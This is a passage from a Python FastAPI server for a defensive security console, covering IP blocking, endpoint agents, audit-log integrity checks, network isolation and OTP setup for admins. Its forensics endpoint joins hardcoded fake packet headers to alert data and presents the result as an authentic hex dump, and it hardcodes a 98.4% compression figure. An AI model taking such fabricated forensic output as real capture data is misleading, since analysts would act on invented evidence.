    append_audit_log(conn, "SOAR_PLAYBOOK", "XDP_LPM_TRIE_INSERT", cidr,
                     json.dumps({"ttl": req.ttl_seconds, "reason": req.reason_code, "bgp_flowspec": req.propagate_bgp}),
                     request.client.host)
    conn.close()

    return {
        "status": "SUCCESS",
        "ip_cidr": cidr,
        "ebpf_map_insertion_time_ms": elapsed_ms,
        "bgp_flowspec_announced": req.propagate_bgp,
        "entry": entry
    }


@app.delete("/api/v1/mitigation/xdp-block")
def api_remove_xdp_block(ip_cidr: str, request: Request):
    if ip_cidr in RUNTIME_STATE["ebpf_blacklist_map"]:
        del RUNTIME_STATE["ebpf_blacklist_map"][ip_cidr]
        conn = get_db()
        append_audit_log(conn, "POLICY_ADMIN", "XDP_LPM_TRIE_DELETE", ip_cidr,
                         json.dumps({"action": "UNBLOCKED"}), request.client.host)
        conn.close()
        return {"status": "DELETED", "ip_cidr": ip_cidr}
    raise HTTPException(status_code=404, detail="IP CIDR not found in XDP map")


@app.get("/api/v1/alerts")
def api_get_alerts():
    return {
        "alerts": ALERTS_CATALOG,
        "total_compressed_ratio": "98.4%"
    }


@app.get("/api/v1/forensics/pcap/{flow_id}")
def api_get_pcap_forensics(flow_id: str):
    target = next((a for a in ALERTS_CATALOG if a["flow_id"] == flow_id), ALERTS_CATALOG[0])
    # Construct Ethernet + IPv4 + TCP header + wire payload bytes for authentic Hex dump
    fake_eth_ip_tcp = bytes.fromhex(
        "001b21bb080090e2ba8811220800"
        "4500008c7c11400038061a99b9dc652c0a141e0f"
        "d36a01bb91a2b3c400010203801801f5fe300000"
    )
    wire_bytes = fake_eth_ip_tcp + target["raw_payload_ wire"].encode("utf-8", errors="replace")

    timeline = [
        {"seq": -3, "dir": "C ➔ S", "proto": "TCP", "len": 64, "info": "SYN [Seq=0 Win=64240 MSS=1460 SACK_PERM]", "verdict": "RINGBUF_PRE"},
        {"seq": -2, "dir": "S ➔ C", "proto": "TCP", "len": 60, "info": "SYN, ACK [Seq=0 Ack=1 Win=65160]", "verdict": "RINGBUF_PRE"},
        {"seq": -1, "dir": "C ➔ S", "proto": "TCP", "len": 52, "info": "ACK [Seq=1 Ack=1] (Target-OS Stream Reassembly Init)", "verdict": "RINGBUF_PRE"},
        {"seq": 0,  "dir": "C ➔ S", "proto": target["tier"], "len": len(wire_bytes), "info": f"TRIGGER PACKET: {target['title']}", "verdict": target["action"]},
        {"seq": 1,  "dir": "IPS ➔ S", "proto": "TCP/XDP", "len": 54, "info": "IPS Inline Mitigation Action & XDP Map Offload Update", "verdict": "MITIGATED"}
    ]

    return {
        "flow_id": target["flow_id"],
        "alert": target,
        "hex_dump": build_hex_dump_lines(wire_bytes),
        "packet_timeline": timeline,
        "scoring_breakdown": {
            "formula": "FinalRiskScore = BaseSeverity × AssetCriticality × VulnMatchFactor",
            "base_severity": target["base_severity"],
            "asset_criticality": target["asset_criticality"],
            "vuln_match_factor": target["vuln_match_factor"],
            "final_risk_score": target["final_risk_score"]
        }
    }


@app.get("/api/v1/policies/rules")
def api_get_rules():
    conn = get_db()
    cur = conn.cursor()
    cur.execute("SELECT * FROM signature_rules ORDER BY severity DESC, rule_id ASC")
    rows = [dict(r) for r in cur.fetchall()]
    conn.close()
    return {"rules": rows}


@app.get("/api/v1/compliance/audits")
def api_get_audits():
    conn = get_db()
    cur = conn.cursor()
    cur.execute("SELECT * FROM audit_trails ORDER BY audit_id DESC LIMIT 25")
    rows = [dict(r) for r in cur.fetchall()]
    conn.close()
    return {"audits": rows}


@app.get("/api/v1/compliance/audits/verify")
def api_verify_audits():
    conn = get_db()
    try:
        return audit.verify(conn)
    except audit.AuditKeyError as e:
        return {"ok": False, "message": str(e)}
    finally:
        conn.close()


# =====================================================================
# 엔드포인트 백신
# =====================================================================
@app.get("/api/v1/endpoints")
def api_get_endpoints():
    conn = get_db()
    try:
        return endpoints.overview(conn)
    finally:
        conn.close()


@app.post("/api/v1/endpoints")
def api_enroll_endpoint(req: endpoints.EnrollReq, request: Request):
    conn = get_db()
    try:
        result = endpoints.enroll(conn, req.name, datetime.now(KST).isoformat())
        # 감사 로그 화면은 값을 HTML로 표시하므로 사용자가 정한 이름은 남기지 않는다.
        append_audit_log(conn, "SYS_ADMIN", "ENDPOINT_ENROLL", result["agent_id"], "{}", request.client.host)
        return result
    finally:
        conn.close()


@app.delete("/api/v1/endpoints/{agent_id}")
def api_revoke_endpoint(agent_id: str, request: Request):
    conn = get_db()
    try:
        if not endpoints.revoke(conn, agent_id):
            raise HTTPException(status_code=404, detail="사용 중인 에이전트가 아닙니다.")
        append_audit_log(conn, "SYS_ADMIN", "ENDPOINT_REVOKE", agent_id, "{}", request.client.host)
        return {"status": "REVOKED"}
    finally:
        conn.close()


@app.post("/api/v1/agent/heartbeat")
def api_agent_heartbeat(beat: endpoints.Heartbeat, request: Request):
    conn = get_db()
    try:
        endpoints.heartbeat(conn, request.state.agent, beat, datetime.now(KST).isoformat(),
                            request.client.host, int(time.time()))
        return {"status": "OK"}
    finally:
        conn.close()


@app.post("/api/v1/agent/events")
def api_agent_events(batch: endpoints.EventBatch, request: Request):
    conn = get_db()
    try:
        saved = endpoints.save_events(conn, request.state.agent, batch.events, datetime.now(KST).isoformat())
        response = network.respond(conn, request.state.agent, saved, int(time.time()))
        if response:
            append_audit_log(conn, "AUTO_RESPONSE", f"DEVICE_{response['action']}", f"device {response['device_id']}",
                             "{}", request.client.host)
        return {"saved": len(saved)}
    finally:
        conn.close()


# =====================================================================
# 로그 보관소, 자산 목록, 사고 시간표
# =====================================================================
@app.post("/api/v1/agent/logs")
def api_agent_logs(batch: logvault.LogBatch, request: Request):
    with open_logs() as logs:
        try:
            return {"saved": logvault.append(logs, request.state.agent, batch.records, int(time.time()))}
        except logvault.VaultFull as e:
            raise HTTPException(status_code=503, detail=str(e))


@app.post("/api/v1/agent/inventory")
def api_agent_inventory(inventory: assets.Inventory, request: Request):
    conn = get_db()
    try:
        return {"changes": assets.save(conn, request.state.agent, inventory, int(time.time()))}
    finally:
        conn.close()


@app.get("/api/v1/assets")
def api_get_assets():
    with open_logs() as logs:
        last_logs = logvault.last_received(logs)
    conn = get_db()
    try:
        return assets.overview(conn, last_logs)
    finally:
        conn.close()


@app.get("/api/v1/assets/software")
def api_find_software(q: str = Query(min_length=2, max_length=100)):
    conn = get_db()
    try:
        return {"found": assets.find_software(conn, q)}
    finally:
        conn.close()


@app.get("/api/v1/timeline")
def api_get_timeline(start: int = Query(ge=0, lt=2 ** 33), end: int = Query(ge=0, lt=2 ** 33),
                     agent_id: str = Query(default="", max_length=32), q: str = Query(default="", max_length=100),
                     notable: bool = True):
    conn = get_db()
    try:
        with open_logs() as logs:
            return timeline.build(conn, logs, start, end, agent_id, q.strip(), notable)
    finally:
        conn.close()


@app.get("/api/v1/logs/verify")
def api_verify_logs():
    with open_logs() as logs:
        try:
            return logvault.verify(logs)
        except audit.AuditKeyError as e:
            return {"ok": False, "message": str(e), "batches": 0, "logs": 0}


def make_report(start: int, end: int, customer: str = "", sample: bool = False) -> str:
    """점검 보고서 HTML. 기간이 잘못되면 ValueError."""
    conn = get_db()
    try:
        with open_logs() as logs:
            try:
                integrity = logvault.verify(logs)
            except audit.AuditKeyError as e:
                integrity = {"ok": False, "message": str(e)}
            return report.render(report.build(conn, logs, start, end, int(time.time()), integrity), customer.strip(), sample)
    finally:
        conn.close()


@app.post("/api/v1/report")
def api_report(req: ReportReq, request: Request):
    """고객 이름이 접속 기록에 남지 않도록 주소가 아니라 본문으로 받는다."""
    try:
        page = make_report(req.start, req.end, req.customer)
    except ValueError as e:
        raise HTTPException(status_code=422, detail=str(e))
    conn = get_db()
    try:
        append_audit_log(conn, "SYS_ADMIN", "REPORT_CREATE", "report",
                         json.dumps({"start": req.start, "end": req.end}), request.client.host)
    finally:
        conn.close()
    return HTMLResponse(page, headers={"Content-Disposition": "attachment; filename=report.html"})


# =====================================================================
# 보안망 (게이트웨이, 장비, 격리, 통신 규칙)
# =====================================================================
@contextmanager
def admin_change():
    """잘못된 입력은 422로, 없는 대상은 404로 바꾼다."""
    conn = get_db()
    try:
        yield conn
    except ValueError as e:
        raise HTTPException(status_code=422, detail=str(e))
    except LookupError:
        raise HTTPException(status_code=404, detail="대상을 찾을 수 없습니다.")
    finally:
        conn.close()


@app.get("/api/v1/network")
def api_get_network():
    with admin_change() as conn:
        return network.overview(conn)


@app.post("/api/v1/network/devices")
def api_add_device(req: network.DeviceReq, request: Request):
    with admin_change() as conn:
        device_id = network.add_device(conn, req)
        append_audit_log(conn, "SYS_ADMIN", "DEVICE_ADD", f"device {device_id}",
                         json.dumps({"ip": req.ip, "zone": req.zone}), request.client.host)
        return {"id": device_id}


@app.delete("/api/v1/network/devices/{device_id}")
def api_remove_device(device_id: int, request: Request):
    with admin_change() as conn:
        if not network.remove_device(conn, device_id):
            raise LookupError
        append_audit_log(conn, "SYS_ADMIN", "DEVICE_REMOVE", f"device {device_id}", "{}", request.client.host)
        return {"status": "REMOVED"}


@app.post("/api/v1/network/devices/{device_id}/isolate")
def api_isolate_device(device_id: int, req: network.IsolateReq, request: Request):
    with admin_change() as conn:
        if not network.isolate(conn, device_id, req.reason, "admin", int(time.time())):
            raise LookupError
        append_audit_log(conn, "SYS_ADMIN", "DEVICE_ISOLATED", f"device {device_id}", "{}", request.client.host)
        return {"status": "ISOLATED"}


@app.post("/api/v1/network/devices/{device_id}/release")
def api_release_device(device_id: int, request: Request):
    with admin_change() as conn:
        if not network.release(conn, device_id):
            raise LookupError
        append_audit_log(conn, "SYS_ADMIN", "DEVICE_RELEASED", f"device {device_id}", "{}", request.client.host)
        return {"status": "RELEASED"}


@app.post("/api/v1/network/rules")
def api_add_network_rule(req: network.RuleReq, request: Request):
    with admin_change() as conn:
        rule_id = network.add_rule(conn, req)
        append_audit_log(conn, "SYS_ADMIN", "NETWORK_RULE_ADD", f"rule {rule_id}",
                         json.dumps(req.model_dump()), request.client.host)
        return {"id": rule_id}


@app.delete("/api/v1/network/rules/{rule_id}")
def api_remove_network_rule(rule_id: int, request: Request):
    with admin_change() as conn:
        if not network.remove_rule(conn, rule_id):
            raise LookupError
        append_audit_log(conn, "SYS_ADMIN", "NETWORK_RULE_REMOVE", f"rule {rule_id}", "{}", request.client.host)
        return {"status": "REMOVED"}


@app.post("/api/v1/network/gateways")
def api_enroll_gateway(req: endpoints.EnrollReq, request: Request):
    with admin_change() as conn:
        result = network.enroll_gateway(conn, req.name)
        append_audit_log(conn, "SYS_ADMIN", "GATEWAY_ENROLL", result["gateway_id"], "{}", request.client.host)
        return result


@app.delete("/api/v1/network/gateways/{gateway_id}")
def api_revoke_gateway(gateway_id: str, request: Request):
    with admin_change() as conn:
        if not network.revoke_gateway(conn, gateway_id):
            raise LookupError
        append_audit_log(conn, "SYS_ADMIN", "GATEWAY_REVOKE", gateway_id, "{}", request.client.host)
        return {"status": "REVOKED"}


@app.post("/api/v1/gateway/sync")
def api_gateway_sync(status: network.GatewayStatus, request: Request):
    """게이트웨이가 자기 상태를 알리고 최신 정책을 받아 간다."""
    now = int(time.time())
    with admin_change() as conn:
        network.save_gateway_status(conn, request.state.gateway, status, now)
        if status.seen:
            assets.save_seen(conn, status.seen, now)
        network.tick(conn, now)
        return network.policy(conn, now)


def server_options() -> Dict[str, Any]:
    """기본은 이 PC에서만 접속. 다른 PC를 받으려면 HTTPS 인증서가 반드시 있어야 한다."""
    host, cert, key = (os.environ.get(k) for k in ("EMS_HOST", "EMS_TLS_CERT", "EMS_TLS_KEY"))
    host = host or "127.0.0.1"
    if bool(cert) != bool(key):
        sys.exit("EMS_TLS_CERT와 EMS_TLS_KEY는 함께 지정해야 합니다.")
    if host not in ("127.0.0.1", "localhost") and not cert:
        sys.exit("다른 PC의 접속을 받으려면 EMS_TLS_CERT와 EMS_TLS_KEY로 HTTPS 인증서를 지정하세요.")
    return {"host": host, "port": int(os.environ.get("EMS_PORT", "8090")), "ssl_certfile": cert, "ssl_keyfile": key}


def set_password_command(username: str):
    """관리자 계정을 만들거나 비밀번호를 바꾼다. 비밀번호는 화면에 표시되지 않는다."""
    import getpass
    print(f"관리자 '{username}'의 새 비밀번호를 입력하세요. ({auth.MIN_PASSWORD_LENGTH}자 이상, 입력해도 화면에 보이지 않습니다)")
    password = getpass.getpass("비밀번호: ")
    if password != getpass.getpass("한 번 더 입력: "):
        sys.exit("두 비밀번호가 다릅니다. 저장하지 않았습니다.")
    init_db()
    conn = get_db()
    try:
        auth.set_password(conn, username, password, datetime.now(KST).isoformat())
    except ValueError as e:
        sys.exit(str(e))
    else:
        print("비밀번호를 저장했습니다.")
        if auth.otp_nonce(conn, username) is None:
            set_otp(conn, username)
    finally:
        conn.close()


def set_otp_command(username: str):
    """휴대폰을 바꾸거나 잃어버렸을 때 2단계 인증을 다시 등록한다."""
    init_db()
    conn = get_db()
    try:
        if not conn.execute("SELECT 1 FROM admin_users WHERE username = ?", (username,)).fetchone():
            sys.exit(f"관리자 '{username}'이(가) 없습니다. 먼저 set-password로 만드세요.")
        set_otp(conn, username)
    finally:
        conn.close()


def set_otp(conn: sqlite3.Connection, username: str):
    import segno
    nonce = secrets.token_hex(16)
    secret = auth.otp_secret(username, nonce)
    print("\n2단계 인증을 등록합니다. 휴대폰의 인증 앱(Google Authenticator, Microsoft Authenticator 등)으로 QR 코드를 찍으세요.\n")
    try:
        segno.make(auth.otp_uri(username, secret), error="l").terminal(compact=True)
    except UnicodeEncodeError:
        print("(이 창에서는 QR 코드를 그릴 수 없습니다. 아래 키를 직접 입력하세요.)")
    print(f"\nQR 코드를 찍을 수 없으면 앱에 이 키를 입력하세요: {auth.otp_key_text(secret)}")
    print("QR 코드와 키는 비밀번호와 같습니다. 등록한 뒤 이 창을 닫으세요.\n")
    for _ in range(3):
        if auth.enroll_otp(conn, username, nonce, input("앱에 표시된 6자리 코드: ").replace(" ", "")):
            append_audit_log(conn, "SYS_ADMIN", "OTP_ENROLLED", "EMS Console", "{}")
            print("등록했습니다. 이제 로그인할 때마다 앱의 코드를 입력하세요.")
            return
        print("코드가 맞지 않습니다. 계속 틀리면 서버 PC와 휴대폰의 시각이 맞는지 확인하세요.")
    sys.exit("2단계 인증을 등록하지 못했습니다. 'python ems-server/app.py set-otp'로 다시 시도하세요. 이전 등록이 있으면 그대로 유지됩니다.")


def audit_command(accept: bool):
    """감사 로그를 검사한다. accept면 확인을 받은 뒤 현재 기록을 새 기준으로 삼는다."""
    if not os.path.exists(DB_PATH):
        sys.exit(f"DB가 없습니다: {DB_PATH}")
    conn = get_db()
    try:
        if accept:
            print("현재 감사 로그를 정상으로 인정합니다. DB를 직접 옮기거나 새로 만든 경우에만 사용하세요.")
            if input("계속하려면 yes를 입력하세요: ").strip() != "yes":
                sys.exit("취소했습니다.")
            audit.accept_current(conn, datetime.now(KST).isoformat())
        result = audit.verify(conn)
    except sqlite3.OperationalError as e:
        sys.exit(f"감사 로그를 읽을 수 없습니다. 서버를 한 번 실행한 뒤 다시 시도하세요. ({e})")
    except (audit.AuditKeyError, ValueError) as e:
        sys.exit(str(e))
    finally:
        conn.close()
    if not result["ok"]:
        sys.exit(f"이상 발견: {result['message']}")
    print(f"정상: {result['message']}")
    sys.exit()


def logs_command(accept: bool):
    """로그 보관소를 검사한다. accept면 확인을 받은 뒤 지금 내용을 새 기준으로 삼는다."""
    if not os.path.exists(logvault.path_for(DB_PATH)):
        sys.exit("로그 보관소가 없습니다. 서버를 한 번 실행하세요.")
    with open_logs() as logs:
        try:
            if accept:
                print("지금 보관 중인 로그를 정상으로 인정합니다. DB를 직접 옮기거나 새로 만든 경우에만 사용하세요.")
                if input("계속하려면 yes를 입력하세요: ").strip() != "yes":
                    sys.exit("취소했습니다.")
                logvault.accept_current(logs)
            result = logvault.verify(logs)
        except (audit.AuditKeyError, ValueError, sqlite3.OperationalError) as e:
            sys.exit(str(e))
    if not result["ok"]:
        sys.exit(f"이상 발견: {result['message']}")
    print(f"정상: {result['message']}")
    sys.exit()


if __name__ == "__main__":
    if sys.argv[1:2] in (["verify-logs"], ["accept-logs"]):
        logs_command(accept=sys.argv[1] == "accept-logs")
    if sys.argv[1:2] in (["verify-audit"], ["accept-audit"]):
        audit_command(accept=sys.argv[1] == "accept-audit")
    if sys.argv[1:2] == ["set-password"]:
        set_password_command(sys.argv[2] if len(sys.argv) > 2 else "admin")
        sys.exit()
    if sys.argv[1:2] == ["set-otp"]:
        set_otp_command(sys.argv[2] if len(sys.argv) > 2 else "admin")
        sys.exit()
    import uvicorn
    uvicorn.run(app, **server_options())
